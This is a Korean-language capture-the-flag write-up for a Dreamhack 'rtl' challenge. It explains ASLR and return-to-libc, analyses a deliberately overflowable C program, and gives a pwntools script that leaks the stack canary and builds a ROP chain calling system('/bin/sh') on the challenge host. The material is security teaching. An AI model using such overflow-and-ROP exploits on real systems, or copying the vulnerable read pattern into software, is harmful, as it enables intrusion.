### 🍞 개념

---

### 👉 ASLR Address Space Layout Randomization

프로세스의 메모리 영역 배치를 실행할 때마다 무작위로 바꿈

공격자가 이 주소에 system()이 있다 같은 고정 주소 가정을 못 하게 만드는 방법

실행 파일 자체(코드/데이터)는 PIE로 컴파일된 경우에만 랜덤화됨

페이지 단위(4KB)로 정렬되기 때문에 하위 12비트는 항상 고정

### 👉 retlibc

공격자가 쉘코드를 주입하는 대신 이미 메모리에 로드되어있는 libc의 plt 주소로 리턴해서 실행시키는 공격 기법

### 🔎 코드 분석

---

```c
// Name: rtl.c
// Compile: gcc -o rtl rtl.c -fno-PIE -no-pie

#include <stdio.h>
#include <unistd.h>

const char* binsh = "/bin/sh";

int main() {
  char buf[0x30];

  setvbuf(stdin, 0, _IONBF, 0);
  setvbuf(stdout, 0, _IONBF, 0);

  // Add system function to plt's entry
  system("echo 'system@plt'");

  // Leak canary
  printf("[1] Leak Canary\n");
  printf("Buf: ");
  read(0, buf, 0x100);
  printf("Buf: %s\n", buf);

  // Overwrite return address
  printf("[2] Overwrite return address\n");
  printf("Buf: ");
  read(0, buf, 0x100);

  return 0;
}

```

<img width="488" height="318" alt="image" src="https://github.com/user-attachments/assets/234c8f90-85b4-4177-9fbf-2665d850ade2" />

카나리 켜져있음

<img width="1364" height="1190" alt="image" src="https://github.com/user-attachments/assets/21bbe847-a3e5-442e-94cf-e63e90ee4f60" />

`0x40`에 `buf`가 위치하는 것을 확인 가능

```c
const char* binsh = "/bin/sh";
```

다행히도 binsh 문자열을 코드 영역에 배치해줌

### 🗡️ 익스플로잇

---

#### 1️⃣ canary 유출

첫 버퍼 오버플로우로 카나리를 유출시킬 수 있음

`rbp-0x40`에 버퍼가 위치하기 때문에 `rbp-0x39`을 날리면 카나리를 유출할 수 있을 것 같기도 함

<img width="2048" height="858" alt="image" src="https://github.com/user-attachments/assets/957023dd-3021-402b-8158-6dabf87925ee" />

```python

payload = b'A'*0x39

# step 1: leack the canary
p.sendafter(b': ', payload)
p.recvuntil(payload)
canary = b'\x00' + p.recv(7)
canary = u64(canary)

print(canary)

p.interactive()
```

#### 2️⃣ Return Address 덮어쓰기

Return Address를 덮어 씌우고 싶지만 코드 내에 쉘 획득 또는 플래그 읽기를 바로 돕는 함수가 없음

우리가 임의로 system 함수를 실행시켜야 함

`system(”/bin/sh”)를` 실행시키기 위해서는 `rdi` (인자)에 `“bin/sh”`를 넣은 상태로 `system@plt`를 호출시키면 된다

**👉 `system@plt` 찾기**

PIE가 켜져 있는 것은 아님, PLT는 코드 세그먼트

<img width="936" height="270" alt="image" src="https://github.com/user-attachments/assets/933ad55b-e6a3-4e3c-9ba4-bd916c700f8d" />

`0x4005d0`

**👉 `"/bin/sh"` 찾기**

전역변수로 이미 존재하기 때문에 코드 영역에 존재

<img width="928" height="172" alt="image" src="https://github.com/user-attachments/assets/7e5d69da-e22c-47a6-af8d-c423cd56f197" />

`0x400874`

**👉 인자 세팅을 위한 `rdi` 가젯 찾기**

<img width="882" height="236" alt="image" src="https://github.com/user-attachments/assets/2c9e2d97-2ac2-40c1-bfbc-bf81d24187ff" />

`0x400853`

```c
system_plt = e.plt['system']
binsh = 0x400874
poprdi = 0x400853
ret = 0x400596

payload = b'A'*0x38 + canary + b'B'*0x8
payload += p64(ret)
payload += p64(poprdi) + p64(binsh)
payload += p64(system_plt)

p.sendafter(b': ', payload)
```

### 전체 코드

```python
from pwn import *

p = remote('host3.dreamhack.games', 17040)
e = ELF("./rtl")

payload = b'A'*0x39

# step 1: leack the canary
p.sendafter(b': ', payload)
p.recvuntil(payload)
canary = b'\x00' + p.recv(7)

print(canary)

# step 2: call system('bin/sh')
system_plt = e.plt['system']
binsh = 0x400874
poprdi = 0x400853
ret = 0x400596

payload = b'A'*0x38 + canary + b'B'*0x8
payload += p64(ret)
payload += p64(poprdi) + p64(binsh)
payload += p64(system_plt)

p.sendafter(b': ', payload)

p.interactive()
```
